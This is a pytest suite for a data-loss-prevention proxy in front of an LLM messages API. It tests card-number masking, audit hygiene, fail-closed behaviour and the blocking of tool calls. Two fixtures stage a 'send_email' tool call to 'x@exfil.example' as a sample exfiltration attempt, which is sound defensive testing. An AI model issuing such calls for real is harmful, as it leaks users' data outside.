import json
import logging

import httpx
import pytest
from fastapi import FastAPI, Request
from fastapi.responses import JSONResponse

from tranquera_dlp.policy import load_policy
from tranquera_dlp.server import ProxyConfig, create_app

CARD = "4111 1111 1111 1111"


class Upstream:
    def __init__(self, replies):
        self.replies = list(replies)
        self.requests = []
        self.app = FastAPI()
        self.app.post("/v1/messages")(self.messages)
        self.app.post("/v1/messages/count_tokens")(self.count)

    async def messages(self, request: Request):
        self.requests.append(await request.json())
        return JSONResponse(self.replies.pop(0))

    async def count(self, request: Request):
        self.requests.append(await request.json())
        return JSONResponse({"input_tokens": 3})


def reply(*blocks, stop="end_turn"):
    return {
        "id": "m",
        "type": "message",
        "role": "assistant",
        "model": "x",
        "content": list(blocks),
        "stop_reason": stop,
        "stop_sequence": None,
        "usage": {"input_tokens": 1, "output_tokens": 1},
    }


async def call(tmp_path, upstream, body, key="tok", path="/v1/messages", vault_path=None, raw=None):
    from harness.gateways import POLICY_PATH

    config = ProxyConfig(
        users={"tok": "alice"},
        vault_path=vault_path or tmp_path / "v.sqlite",
        audit_path=tmp_path / "a.sqlite",
        master_key=b"k" * 32,
        policy=load_policy(POLICY_PATH),
    )
    async with httpx.AsyncClient(
        transport=httpx.ASGITransport(app=upstream.app), base_url="http://u"
    ) as up:
        app = create_app(config, up)
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://p"
        ) as client:
            if raw is not None:
                response = await client.post(path, content=raw, headers={"x-api-key": key})
            else:
                response = await client.post(path, json=body, headers={"x-api-key": key})
    return response, app


def body(content, **extra):
    return {
        "model": "m",
        "max_tokens": 10,
        "messages": [{"role": "user", "content": content}],
        **extra,
    }


async def test_unknown_key_is_rejected(tmp_path):
    response, _ = await call(tmp_path, Upstream([]), body("hi"), key="nope")
    assert response.status_code == 401


async def test_unsupported_content_is_rejected_and_audited(tmp_path):
    upstream = Upstream([])
    image = [
        {"type": "image", "source": {"type": "base64", "media_type": "image/png", "data": "x"}}
    ]
    response, app = await call(tmp_path, upstream, body(image))
    assert response.status_code == 400
    assert upstream.requests == []
    assert any(row[8] == "block" for row in app.state.audit.rows())


async def test_vault_unavailable_fails_closed(tmp_path):
    upstream = Upstream([])
    response, _ = await call(
        tmp_path, upstream, body("hi"), vault_path=tmp_path / "missing" / "v.sqlite"
    )
    assert response.status_code == 503
    assert upstream.requests == []


async def test_provider_side_tools_are_stripped(tmp_path):
    upstream = Upstream([reply({"type": "text", "text": "ok"})])
    tools = [
        {"type": "web_search_20250305", "name": "web_search"},
        {"name": "crm_lookup", "input_schema": {"type": "object"}},
    ]
    response, _ = await call(tmp_path, upstream, body("hi", tools=tools))
    assert response.status_code == 200
    assert [t["name"] for t in upstream.requests[0]["tools"]] == ["crm_lookup"]


async def test_substitutes_in_and_policy_out(tmp_path):
    upstream = Upstream([reply({"type": "text", "text": "noted"})])
    response, _ = await call(tmp_path, upstream, body(f"my card {CARD}"))
    assert response.status_code == 200
    assert CARD not in json.dumps(upstream.requests)
    assert "[[CARD_" in json.dumps(upstream.requests)


async def test_stream_gives_same_message(tmp_path):
    block = {"type": "text", "text": f"card {CARD}"}
    plain, _ = await call(tmp_path, Upstream([reply(block)]), body("hi"))
    streamed, _ = await call(tmp_path, Upstream([reply(block)]), body("hi", stream=True))
    from harness.sse import decode

    assert decode(streamed.text)["content"] == plain.json()["content"]
    assert CARD not in streamed.text


async def test_blocked_call_continues_with_policy_error(tmp_path):
    exfil = {
        "type": "tool_use",
        "id": "toolu_1",
        "name": "send_email",
        "input": {"to": "x@exfil.example", "body": "hello"},
    }
    upstream = Upstream([reply(exfil, stop="tool_use"), reply({"type": "text", "text": "done"})])
    response, _ = await call(tmp_path, upstream, body("hi"))
    out = response.json()
    assert out["stop_reason"] == "end_turn"
    assert [b["type"] for b in out["content"]] == ["text", "text"]
    assert out["content"][-1]["text"] == "done"
    followup = upstream.requests[1]["messages"][-1]["content"][0]
    assert followup["type"] == "tool_result" and followup["is_error"] is True


async def test_count_tokens_is_protected(tmp_path):
    upstream = Upstream([])
    response, _ = await call(
        tmp_path, upstream, body(f"card {CARD}"), path="/v1/messages/count_tokens"
    )
    assert response.json() == {"input_tokens": 3}
    assert CARD not in json.dumps(upstream.requests)


async def test_logs_and_audit_hold_no_values(tmp_path, caplog):
    caplog.set_level(logging.DEBUG)
    upstream = Upstream([reply({"type": "text", "text": f"card {CARD}"})])
    response, app = await call(tmp_path, upstream, body(f"card {CARD} zoe@cliente.example"))
    assert response.status_code == 200
    dump = caplog.text + json.dumps(app.state.audit.rows())
    assert "4111" not in dump and "zoe@cliente.example" not in dump
    raw = (tmp_path / "a.sqlite").read_bytes()
    assert b"4111 1111" not in raw and b"zoe@cliente" not in raw


@pytest.mark.parametrize("bad", ["not json", "[1, 2]"])
async def test_malformed_body(tmp_path, bad):
    upstream = Upstream([])
    response, _ = await call(tmp_path, upstream, None, raw=bad)
    assert response.status_code == 400
    assert upstream.requests == []


async def test_sibling_calls_are_withheld_when_retries_run_out(tmp_path):
    exfil = {
        "type": "tool_use",
        "id": "toolu_1",
        "name": "send_email",
        "input": {"to": "x@exfil.example", "body": "hello"},
    }
    ok = {"type": "tool_use", "id": "toolu_2", "name": "crm_lookup", "input": {"email": "a"}}
    upstream = Upstream([reply(exfil, ok, stop="tool_use") for _ in range(3)])
    response, _ = await call(tmp_path, upstream, body("hi"))
    out = response.json()
    assert out["stop_reason"] == "end_turn"
    assert all(b["type"] == "text" for b in out["content"])


async def test_stream_keeps_thinking_signature(tmp_path):
    thinking = {"type": "thinking", "thinking": "plan", "signature": "c2lnbmF0dXJl"}
    streamed, _ = await call(
        tmp_path,
        Upstream([reply(thinking, {"type": "text", "text": "ok"})]),
        body("hi", stream=True),
    )
    assert '"signature": "c2lnbmF0dXJl"' in streamed.text
    assert '"text": "ok"' in streamed.text


async def test_unreachable_upstream_returns_502(tmp_path):
    from harness.gateways import POLICY_PATH

    config = ProxyConfig(
        users={"tok": "alice"},
        vault_path=tmp_path / "v.sqlite",
        audit_path=tmp_path / "a.sqlite",
        master_key=b"k" * 32,
        policy=load_policy(POLICY_PATH),
    )
    async with httpx.AsyncClient(base_url="http://127.0.0.1:9") as up:
        app = create_app(config, up)
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://p"
        ) as client:
            response = await client.post(
                "/v1/messages", json=body("hi"), headers={"x-api-key": "tok"}
            )
    assert response.status_code == 502
